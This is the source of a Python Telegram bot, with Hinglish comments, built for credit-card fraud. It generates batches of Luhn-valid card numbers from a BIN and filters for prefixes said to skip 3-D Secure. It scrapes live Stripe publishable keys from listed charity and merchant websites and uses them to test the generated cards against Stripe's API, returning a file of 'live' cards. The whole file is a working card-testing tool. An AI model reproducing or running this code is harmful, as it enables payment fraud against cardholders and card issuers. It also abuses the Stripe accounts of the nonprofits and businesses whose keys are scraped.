# cc_checker_bot.py
import re
import os
import random
import asyncio
import aiohttp
from io import BytesIO
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import (
    ApplicationBuilder,
    CommandHandler,
    MessageHandler,
    CallbackQueryHandler,
    ContextTypes,
    filters,
)

BOT_TOKEN = os.environ["BOT_TOKEN"]

NON_VBV_PREFIXES = [
    "400115", "400563", "400906", "401053", "401178", "402361",
    "403764", "404588", "405412", "406123", "407158", "408234",
    "409312", "410001", "411090", "412167", "413245", "414322",
    "415401", "416478", "417556", "418634", "419712", "420789",
    "421867", "422945", "424023", "425101", "426178", "427256",
    "428334", "429412", "430489", "431567", "432645", "433723",
    "434801", "435878", "436956", "438034", "439112", "440189",
    "441267", "442345", "443423", "444501", "445578", "446656",
    "447734", "448812", "449889", "450967", "452045", "453123",
    "454201", "455278", "456356", "457434", "458512", "459589",
    "460667", "461745", "462823", "463901", "464978", "466056",
    "467134", "468212", "469289", "470367", "471445", "472523",
    "473601", "474678", "475756", "476834", "477912", "478989",
    "480067", "481145", "482223", "483301", "484378", "485456",
    "486534", "487612", "488689", "489767", "490845", "491923",
    "493001", "494078", "495156", "496234", "497312", "498389",
    "499467", "400229", "401147", "402065", "403983", "404901",
    "405819", "406737", "407655", "408573", "409491", "410409",
    "411327", "412245", "413163", "414081", "415999", "416917",
    "417835", "418753", "419671", "420589", "421507", "422425",
    "423343", "424261", "425179", "426097", "427015", "428933",
    "429851", "430769", "431687", "432605", "433523", "434441",
    "435359", "436277", "437195", "438113", "439031", "440949",
    "441867", "442785", "443703", "444621", "445539", "446457",
    "447375", "448293", "449211", "450129", "451047", "452965",
    "453883", "454801", "455719", "456637", "457555", "458473",
    "459391", "460309", "461227", "462145", "463063", "463981",
    "464899", "465817", "466735", "467653", "468571", "469489",
]

# ─── Scrape Targets — 2 sets ──────────────────────────────────────
SCRAPE_TARGETS_DEFAULT = [
    "https://www.savethemanatee.org/donate/",
    "https://donate.wikimedia.org/",
    "https://www.khanacademy.org/donate",
    "https://www.doctorswithoutborders.org/donate",
    "https://www.aclu.org/donate",
    "https://www.eff.org/donate",
    "https://www.npr.org/",
    "https://www.propublica.org/donate",
    "https://www.patreon.com/",
    "https://www.medium.com/",
]

SCRAPE_TARGETS_EXTRA = [
    "https://www.plannedparenthood.org/donate",
    "https://www.theatlantic.com/",
    "https://www.change.org/",
    "https://www.gofundme.com/",
    "https://www.kickstarter.com/",
    "https://www.indiegogo.com/",
    "https://store.steampowered.com/",
    "https://www.digitalocean.com/",
    "https://www.namecheap.com/",
    "https://www.squarespace.com/",
    "https://www.shopify.com/",
    "https://www.bigcartel.com/",
    "https://www.memberful.com/",
    "https://www.podia.com/",
    "https://www.teachable.com/",
]

user_state:    dict[int, str]  = {}
cached_pk_key: dict[str, str]  = {}  # global cache taaki baar baar scrape na ho

# ─── Luhn ─────────────────────────────────────────────────────────
def luhn_check(card_number: str) -> bool:
    digits = [int(d) for d in card_number if d.isdigit()]
    if not (13 <= len(digits) <= 19):
        return False
    total = 0
    for i, d in enumerate(digits[::-1]):
        if i % 2 == 1:
            d *= 2
            if d > 9:
                d -= 9
        total += d
    return total % 10 == 0

def luhn_complete(partial: str) -> str:
    digits = [int(d) for d in partial] + [0]
    total  = 0
    for i, d in enumerate(digits[::-1]):
        if i == 0:
            continue
        if i % 2 == 1:
            d *= 2
            if d > 9:
                d -= 9
        total += d
    digits[-1] = (10 - (total % 10)) % 10
    return "".join(str(d) for d in digits)

# ─── Generator ────────────────────────────────────────────────────
def generate_cc(bin_prefix: str, length: int = 16) -> str:
    pad    = length - 1 - len(bin_prefix)
    middle = "".join(str(random.randint(0, 9)) for _ in range(max(pad, 0)))
    return luhn_complete(bin_prefix + middle)

def random_expiry():
    return str(random.randint(1, 12)).zfill(2), str(random.randint(26, 30))

def random_cvv(amex: bool = False) -> str:
    return "".join(str(random.randint(0, 9)) for _ in range(4 if amex else 3))

def generate_batch(bin_prefix: str, count: int = 1000) -> list[dict]:
    is_amex = bin_prefix.startswith("3")
    cards, seen, attempts = [], set(), 0
    while len(cards) < count and attempts < count * 5:
        attempts += 1
        cc = generate_cc(bin_prefix)
        if cc in seen:
            continue
        seen.add(cc)
        m, y = random_expiry()
        cards.append({"card": cc, "month": m, "year": y, "cvv": random_cvv(is_amex)})
    return cards

# ─── VBV ──────────────────────────────────────────────────────────
def check_vbv(card: str, bin_data: dict) -> str:
    if card[:6] in NON_VBV_PREFIXES:
        return "non_vbv"
    if bin_data.get("prepaid"):
        return "non_vbv"
    if bin_data.get("type", "").lower() == "debit" and bin_data.get("scheme", "").lower() in ["visa", "mastercard"]:
        return "likely_non_vbv"
    if any(x in bin_data.get("brand", "").lower() for x in ["corporate", "business", "purchasing"]):
        return "non_vbv"
    return "vbv"

def vbv_label(status: str) -> str:
    return {
        "non_vbv":        "🟢 Non-VBV",
        "likely_non_vbv": "🟡 Likely Non-VBV",
        "vbv":            "🔴 VBV",
    }.get(status, "🔴 VBV")

# ─── BIN Lookup ───────────────────────────────────────────────────
async def bin_lookup(bin_number: str) -> dict:
    try:
        async with aiohttp.ClientSession() as s:
            async with s.get(
                f"https://lookup.binlist.net/{bin_number[:8]}",
                headers={"Accept-Version": "3"},
                timeout=aiohttp.ClientTimeout(total=5),
            ) as r:
                if r.status == 200:
                    return await r.json()
    except Exception:
        pass
    return {}

# ─── Brand ────────────────────────────────────────────────────────
def detect_brand(number: str) -> str:
    n = number.replace(" ", "").replace("-", "")
    for brand, pattern in {
        "Visa":        r"^4[0-9]{12}(?:[0-9]{3})?$",
        "Mastercard":  r"^5[1-5][0-9]{14}$|^2(2[2-9][1-9]|[3-6][0-9]{2}|7[01][0-9]|720)[0-9]{12}$",
        "Amex":        r"^3[47][0-9]{13}$",
        "Discover":    r"^6(?:011|5[0-9]{2})[0-9]{12}$",
        "JCB":         r"^(?:2131|1800|35\d{3})\d{11}$",
        "Diners Club": r"^3(?:0[0-5]|[68][0-9])[0-9]{11}$",
        "UnionPay":    r"^(62[0-9]{14,17})$",
        "Maestro":     r"^(?:5018|5020|5038|6304|6759|6761|6763)[0-9]{8,15}$",
        "Mir":         r"^220[0-4][0-9]{12}$",
    }.items():
        if re.match(pattern, n):
            return brand
    return "Unknown"

# ─── Stripe Scraper ───────────────────────────────────────────────
async def scrape_one(session: aiohttp.ClientSession, url: str) -> str | None:
    try:
        headers = {
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0 Safari/537.36",
            "Accept":     "text/html,application/xhtml+xml,*/*;q=0.8",
        }
        async with session.get(url, headers=headers, timeout=aiohttp.ClientTimeout(total=8)) as r:
            if r.status == 200:
                text = await r.text()
                for pat in [
                    r'pk_live_[a-zA-Z0-9]{20,100}',
                    r'publishableKey["\s:=]+["\']?(pk_live_[a-zA-Z0-9]{20,100})',
                    r'stripeKey["\s:=]+["\']?(pk_live_[a-zA-Z0-9]{20,100})',
                    r'STRIPE_KEY["\s:=]+["\']?(pk_live_[a-zA-Z0-9]{20,100})',
                    r'NEXT_PUBLIC_STRIPE["\s:=]+["\']?(pk_live_[a-zA-Z0-9]{20,100})',
                ]:
                    m = re.search(pat, text)
                    if m:
                        key = (m.group(1) if m.lastindex else m.group(0)).strip("\"' ")
                        if key.startswith("pk_live_"):
                            return key
    except Exception:
        pass
    return None

async def get_stripe_key(targets: list[str], progress_msg=None) -> dict:
    """Returns {key, tried, found_at}"""
    tried = 0
    async with aiohttp.ClientSession() as session:
        for url in targets:
            tried += 1
            if progress_msg:
                try:
                    await progress_msg.edit_text(
                        f"🔑 *Stripe key dhundh raha hun...*\n\n"
                        f"Sites tried: `{tried}/{len(targets)}`\n"
                        f"Current: `{url[:45]}`",
                        parse_mode="Markdown",
                    )
                except Exception:
                    pass
            key = await scrape_one(session, url)
            if key:
                return {"key": key, "tried": tried, "found_at": url}
    return {"key": None, "tried": tried, "found_at": None}

# ─── Stripe Gateway Check ─────────────────────────────────────────
LIVE_CODES = {
    "card_declined", "insufficient_funds", "do_not_honor",
    "transaction_not_allowed", "card_not_supported",
    "currency_not_supported", "duplicate_transaction",
}
DEAD_CODES = {
    "incorrect_number", "invalid_number", "invalid_expiry_month",
    "invalid_expiry_year", "invalid_cvc", "expired_card",
    "lost_card", "stolen_card",
}

async def stripe_check(session: aiohttp.ClientSession, card: dict, pk_key: str) -> dict:
    data = {
        "type":                  "card",
        "card[number]":          card["card"],
        "card[exp_month]":       card["month"],
        "card[exp_year]":        "20" + card["year"],
        "card[cvc]":             card["cvv"],
        "billing_details[name]": "John Doe",
    }
    headers = {
        "Authorization": f"Bearer {pk_key}",
        "Content-Type":  "application/x-www-form-urlencoded",
        "User-Agent":    "Mozilla/5.0",
    }
    try:
        async with session.post(
            "https://api.stripe.com/v1/payment_methods",
            data=data, headers=headers,
            timeout=aiohttp.ClientTimeout(total=10),
        ) as r:
            resp = await r.json()
            if r.status == 200 and resp.get("id"):
                return {"status": "live", "msg": "Charged ✅"}
            err  = resp.get("error", {})
            code = err.get("code", "")
            msg  = err.get("message", "unknown")[:40]
            if code in LIVE_CODES:
                return {"status": "live",    "msg": msg}
            elif code in DEAD_CODES:
                return {"status": "dead",    "msg": msg}
            else:
                return {"status": "unknown", "msg": msg}
    except asyncio.TimeoutError:
        return {"status": "unknown", "msg": "Timeout"}
    except Exception as e:
        return {"status": "unknown", "msg": str(e)[:40]}

# ─── Parse / Build ────────────────────────────────────────────────
def parse_cc_input(text: str) -> dict | None:
    parts   = re.split(r"[|\s/]+", text.strip())
    cleaned = re.sub(r"[\s\-]", "", parts[0]) if parts else ""
    if not cleaned.isdigit() or not (13 <= len(cleaned) <= 19):
        return None
    return {
        "card":  cleaned,
        "month": parts[1] if len(parts) > 1 else "??",
        "year":  parts[2] if len(parts) > 2 else "????",
        "cvv":   parts[3] if len(parts) > 3 else "???",
    }

def build_result(parsed: dict, luhn: bool, bin_data: dict) -> str:
    card  = parsed["card"]
    b     = bin_data
    lines = [
        f"💳 `{card[:6]}{'x'*(len(card)-10)}{card[-4:]}`\n",
        f"**Luhn:** {'✅ Valid' if luhn else '❌ Invalid'}",
        f"**3DS/VBV:** {vbv_label(check_vbv(card, b))}",
        f"**Brand:** {b.get('brand', detect_brand(card))}",
        f"**Scheme:** {b.get('scheme', '?').upper()}",
        f"**Type:** {b.get('type', '?').capitalize()}",
        f"**Prepaid:** {'Yes' if b.get('prepaid') else 'No'}\n",
        f"**Expiry:** {parsed['month']}/{parsed['year']} | **CVV:** {parsed['cvv']}\n",
        f"**Bank:** {b.get('bank', {}).get('name', '?')}",
        f"**Country:** {b.get('country', {}).get('emoji', '')} "
            f"{b.get('country', {}).get('name', '?')} "
            f"({b.get('country', {}).get('currency', '?')})",
    ]
    return "\n".join(lines)

# ─── Keyboards ────────────────────────────────────────────────────
def main_menu() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup([
        [
            InlineKeyboardButton("🔍 Check CC",      callback_data="menu_chk"),
            InlineKeyboardButton("⚙️ Generate BIN",  callback_data="menu_gen"),
        ],
        [
            InlineKeyboardButton("🤖 Auto Mode",     callback_data="menu_auto"),
            InlineKeyboardButton("🔄 More Scrape",   callback_data="menu_scrape"),
        ],
        [
            InlineKeyboardButton("ℹ️ Help",           callback_data="menu_help"),
        ],
    ])

def back_kb() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup([[InlineKeyboardButton("🔙 Back", callback_data="menu_main")]])

# ─── /start ───────────────────────────────────────────────────────
async def start(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    user_state.pop(update.effective_user.id, None)
    text = "👾 *CC Checker + Generator Bot*\n━━━━━━━━━━━━━━━━━━━━━\nNeeche se option choose karo 👇"
    if update.message:
        await update.message.reply_text(text, parse_mode="Markdown", reply_markup=main_menu())
    else:
        await update.callback_query.edit_message_text(text, parse_mode="Markdown", reply_markup=main_menu())

# ─── Buttons ──────────────────────────────────────────────────────
async def button_handler(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    q   = update.callback_query
    uid = q.from_user.id
    await q.answer()

    if q.data == "menu_main":
        user_state.pop(uid, None)
        await q.edit_message_text(
            "👾 *CC Checker + Generator Bot*\n━━━━━━━━━━━━━━━━━━━━━\nNeeche se option choose karo 👇",
            parse_mode="Markdown", reply_markup=main_menu(),
        )

    elif q.data == "menu_chk":
        user_state[uid] = "awaiting_chk"
        await q.edit_message_text(
            "🔍 *Check CC*\n\nCard bhejo:\n`4111111111111111|12|26|123`",
            parse_mode="Markdown", reply_markup=back_kb(),
        )

    elif q.data == "menu_gen":
        user_state[uid] = "awaiting_gen"
        await q.edit_message_text(
            "⚙️ *Generate BIN*\n\n"
            "BIN bhejo (min 6 digits):\n`414720`\n\n"
            "✅ Non-VBV filter\n"
            "✅ Stripe gateway check\n"
            "✅ Sirf pass wale file mein",
            parse_mode="Markdown", reply_markup=back_kb(),
        )

    elif q.data == "menu_auto":
        user_state[uid] = "awaiting_auto"
        await q.edit_message_text(
            "🤖 *Auto Mode*\n\n"
            "BIN bhejo — full pipeline:\n"
            "1️⃣ 1000 CCs generate\n"
            "2️⃣ Luhn check\n"
            "3️⃣ Non-VBV filter\n"
            "4️⃣ Stripe key auto-scrape\n"
            "5️⃣ Live gateway check\n"
            "6️⃣ File mein sirf pass wale",
            parse_mode="Markdown", reply_markup=back_kb(),
        )

    elif q.data == "menu_scrape":
        # extra sites se scrape karo
        await q.edit_message_text(
            "🔄 *More Scrape*\n\n"
            f"Extra {len(SCRAPE_TARGETS_EXTRA)} sites se Stripe key dhundhunga...",
            parse_mode="Markdown",
        )
        prog_msg = await q.message.reply_text("🔑 Shuru ho raha hun...")
        result   = await get_stripe_key(SCRAPE_TARGETS_EXTRA, progress_msg=prog_msg)

        if result["key"]:
            cached_pk_key["current"] = result["key"]
            await prog_msg.edit_text(
                f"✅ *Stripe Key Mili!*\n\n"
                f"Sites tried: `{result['tried']}`\n"
                f"Found at: `{result['found_at'][:50]}`\n"
                f"Key: `{result['key'][:20]}...`\n\n"
                f"Ab /gen ya Auto Mode use karo — yeh key use hogi.",
                parse_mode="Markdown",
                reply_markup=main_menu(),
            )
        else:
            await prog_msg.edit_text(
                f"❌ *Stripe Key Nahi Mili*\n\n"
                f"Sites tried: `{result['tried']}`\n"
                f"Koi bhi site pe key nahi thi.\n\n"
                f"File bheji jayegi lekin gateway check nahi hoga.",
                parse_mode="Markdown",
                reply_markup=main_menu(),
            )

    elif q.data == "menu_help":
        await q.edit_message_text(
            "ℹ️ *Help*\n━━━━━━━━━━━━━━━━━━━━━\n"
            "🔍 *Check CC* — single card check\n"
            "⚙️ *Generate* — BIN se 1000 CCs, filtered\n"
            "🤖 *Auto* — full pipeline\n"
            "🔄 *More Scrape* — extra 15 sites se Stripe key dhundho\n"
            "━━━━━━━━━━━━━━━━━━━━━\n"
            "`/chk` `/gen <bin>` `/auto <bin>`",
            parse_mode="Markdown", reply_markup=back_kb(),
        )

# ─── Message Router ───────────────────────────────────────────────
async def message_router(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    uid   = update.effective_user.id
    text  = update.message.text.strip()
    state = user_state.get(uid)
    if state == "awaiting_chk":
        user_state.pop(uid, None)
        await do_check(update, text)
    elif state in ("awaiting_gen", "awaiting_auto"):
        user_state.pop(uid, None)
        await do_gen(update, text)
    else:
        if parse_cc_input(text):
            await do_check(update, text)
        else:
            await update.message.reply_text("❓ /start bhejo.", reply_markup=main_menu())

# ─── Check Single CC ──────────────────────────────────────────────
async def do_check(update: Update, text: str):
    parsed = parse_cc_input(text)
    if not parsed:
        await update.message.reply_text("❌ Format galat.\n`CC|MM|YY|CVV`", parse_mode="Markdown")
        return
    msg      = await update.message.reply_text("🔍 Checking...")
    luhn     = luhn_check(parsed["card"])
    bin_data = await bin_lookup(parsed["card"])
    await msg.edit_text(build_result(parsed, luhn, bin_data), parse_mode="Markdown", reply_markup=main_menu())

# ─── Auto Gen + Filter + Gateway ──────────────────────────────────
async def do_gen(update: Update, raw_bin: str):
    if not raw_bin.isdigit() or len(raw_bin) < 6:
        await update.message.reply_text("❌ BIN min 6 digits ka hona chahiye.")
        return

    # Step 1
    msg = await update.message.reply_text(
        f"1️⃣ BIN `{raw_bin}` se 1000 CCs generate ho rahi hain...",
        parse_mode="Markdown",
    )
    batch = generate_batch(raw_bin, 1000)

    # Step 2 — Luhn
    await msg.edit_text(f"2️⃣ Luhn check chal raha hai...", parse_mode="Markdown")
    luhn_valid = [c for c in batch if luhn_check(c["card"])]

    # Step 3 — BIN + VBV
    await msg.edit_text(f"3️⃣ BIN lookup + Non-VBV filter...", parse_mode="Markdown")
    bin_data   = await bin_lookup(raw_bin)
    vbv_status = check_vbv(raw_bin + "0" * 10, bin_data)

    scheme       = bin_data.get("scheme", "?").upper()
    card_type    = bin_data.get("type", "?").capitalize()
    bank_name    = bin_data.get("bank", {}).get("name", "?")
    country_name = bin_data.get("country", {}).get("name", "?")
    country_flag = bin_data.get("country", {}).get("emoji", "")

    if vbv_status == "vbv":
        await msg.edit_text(
            f"❌ BIN `{raw_bin}` VBV hai.\n"
            f"Non-VBV BIN use karo — koi file nahi bhejenge.",
            parse_mode="Markdown", reply_markup=main_menu(),
        )
        return

    non_vbv_cards = luhn_valid

    # Step 4 — Stripe key
    await msg.edit_text(
        f"4️⃣ Stripe key dhundh raha hun...\n"
        f"(`{len(SCRAPE_TARGETS_DEFAULT)}` sites try karunga)",
        parse_mode="Markdown",
    )

    # cached key use karo agar pehle se hai
    pk_result = None
    if cached_pk_key.get("current"):
        pk_result = {"key": cached_pk_key["current"], "tried": 0, "found_at": "cache"}
    else:
        pk_result = await get_stripe_key(SCRAPE_TARGETS_DEFAULT, progress_msg=msg)
        if pk_result["key"]:
            cached_pk_key["current"] = pk_result["key"]

    pk_key     = pk_result["key"]
    sites_tried = pk_result["tried"]
    found_at   = pk_result["found_at"] or "—"
    key_status  = (
        f"✅ Mili (`{sites_tried}` sites try ki)\nFound: `{found_at[:40]}`"
        if pk_key else
        f"❌ Nahi Mili (`{sites_tried}` sites try ki)\n⚠️ Gateway check nahi hoga"
    )

    # Step 5 — Gateway check
    live_cards = []

    if pk_key:
        await msg.edit_text(
            f"5️⃣ Gateway check chal raha hai...\n"
            f"Cards: `{len(non_vbv_cards)}`",
            parse_mode="Markdown",
        )
        semaphore = asyncio.Semaphore(10)

        async def check_one(session: aiohttp.ClientSession, card: dict):
            async with semaphore:
                result = await stripe_check(session, card, pk_key)
                if result["status"] == "live":
                    live_cards.append({**card, "gateway_msg": result["msg"]})
                await asyncio.sleep(0.1)

        async with aiohttp.ClientSession() as session:
            tasks      = [check_one(session, c) for c in non_vbv_cards]
            chunk_size = 50
            for i in range(0, len(tasks), chunk_size):
                await asyncio.gather(*tasks[i:i + chunk_size])
                try:
                    await msg.edit_text(
                        f"5️⃣ Gateway checking...\n"
                        f"`{min(i+chunk_size, len(tasks))}/{len(tasks)}` done\n"
                        f"Live: `{len(live_cards)}`",
                        parse_mode="Markdown",
                    )
                except Exception:
                    pass
    else:
        # key nahi mili — Non-VBV save karo but clearly batao
        live_cards = non_vbv_cards
        for c in live_cards:
            c["gateway_msg"] = "No Gateway Check"

    # Build file
    gateway_used = "Yes" if pk_key else "No — Stripe key nahi mili"
    file_lines   = [
        f"# BIN: {raw_bin}",
        f"# {scheme} | {card_type} | {bank_name}",
        f"# {country_flag} {country_name}",
        f"# VBV: {vbv_label(vbv_status)}",
        f"# Stripe Key Used: {gateway_used}",
        f"# Sites Scraped: {sites_tried}",
        f"# Total Generated: {len(batch)}",
        f"# Non-VBV: {len(non_vbv_cards)}",
        f"# Live / Saved: {len(live_cards)}",
        f"# Format: CC|MM|YY|CVV|STATUS",
        "",
    ]
    for c in live_cards:
        file_lines.append(f"{c['card']}|{c['month']}|{c['year']}|{c['cvv']}|{c.get('gateway_msg','')}")

    file_obj      = BytesIO("\n".join(file_lines).encode())
    file_obj.name = f"live_{raw_bin}.txt"

    summary = (
        f"✅ *Done! BIN `{raw_bin}`*\n\n"
        f"💳 {scheme} | {card_type}\n"
        f"🏦 {bank_name}\n"
        f"🌍 {country_flag} {country_name}\n"
        f"🛡 {vbv_label(vbv_status)}\n\n"
        f"🔑 *Stripe Key:* {key_status}\n\n"
        f"📊 *Results:*\n"
        f"Generated: `{len(batch)}`\n"
        f"Non-VBV: `{len(non_vbv_cards)}`\n"
        f"{'✅ Live' if pk_key else '📁 Saved (No Gateway)'}: `{len(live_cards)}`"
    )

    await msg.delete()
    await update.message.reply_text(summary, parse_mode="Markdown", reply_markup=main_menu())
    await update.message.reply_document(
        document=file_obj,
        filename=f"live_{raw_bin}.txt",
        caption=(
            f"✅ {len(live_cards)} live CCs | BIN: {raw_bin}"
            if pk_key else
            f"⚠️ {len(live_cards)} Non-VBV CCs | BIN: {raw_bin} | Gateway check nahi hua"
        ),
    )

# ─── Commands ─────────────────────────────────────────────────────
async def cmd_chk(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    text = " ".join(ctx.args).strip() if ctx.args else ""
    if text:
        await do_check(update, text)
    else:
        user_state[update.effective_user.id] = "awaiting_chk"
        await update.message.reply_text("🔍 Card bhejo:", reply_markup=back_kb())

async def cmd_gen(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    raw_bin = ctx.args[0].strip() if ctx.args else ""
    if raw_bin:
        await do_gen(update, raw_bin)
    else:
        user_state[update.effective_user.id] = "awaiting_gen"
        await update.message.reply_text("⚙️ BIN bhejo:", reply_markup=back_kb())

async def cmd_auto(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    raw_bin = ctx.args[0].strip() if ctx.args else ""
    if raw_bin:
        await do_gen(update, raw_bin)
    else:
        user_state[update.effective_user.id] = "awaiting_auto"
        await update.message.reply_text("🤖 BIN bhejo:", reply_markup=back_kb())

# ─── Main ─────────────────────────────────────────────────────────
def main():
    app = ApplicationBuilder().token(BOT_TOKEN).build()
    app.add_handler(CommandHandler("start", start))
    app.add_handler(CommandHandler("help",  start))
    app.add_handler(CommandHandler("chk",   cmd_chk))
    app.add_handler(CommandHandler("gen",   cmd_gen))
    app.add_handler(CommandHandler("auto",  cmd_auto))
    app.add_handler(CallbackQueryHandler(button_handler))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, message_router))
    print("Bot running...")
    app.run_polling()

if __name__ == "__main__":
    main()
